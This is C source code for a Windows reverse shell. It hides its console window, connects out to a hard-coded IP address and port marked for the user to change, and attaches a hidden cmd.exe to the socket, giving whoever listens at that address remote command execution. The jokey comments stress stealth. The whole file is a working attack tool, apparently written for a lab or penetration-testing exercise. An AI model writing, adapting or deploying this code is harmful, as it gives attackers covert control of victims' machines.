#include <winsock2.h>
#include <windows.h>
#pragma comment(lib, "ws2_32.lib")

int main() {
    FreeConsole();  // be vewwwy vewwy quiet
    WSADATA wsa;
    WSAStartup(MAKEWORD(2, 2), &wsa);

    SOCKET s = WSASocket(AF_INET, SOCK_STREAM, IPPROTO_TCP, NULL, 0, 0);

    sockaddr_in srv;
    srv.sin_family = AF_INET;
    srv.sin_port = htons(8556); // changemeeeee
    srv.sin_addr.s_addr = inet_addr("10.200.68.129"); // changemeeeee

    // reach out and touch yourself
    if (connect(s, (sockaddr*)&srv, sizeof(srv)) == SOCKET_ERROR) return 0;

    STARTUPINFO si;
    ZeroMemory(&si, sizeof(si));
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESTDHANDLES | STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;  // no showie things!
    si.hStdInput = si.hStdOutput = si.hStdError = (HANDLE)s;

    PROCESS_INFORMATION pi;
    CreateProcess(NULL, (LPSTR)"cmd.exe", NULL, NULL, TRUE, 0, NULL, NULL, &si, &pi);

    closesocket(s);
    WSACleanup();
}
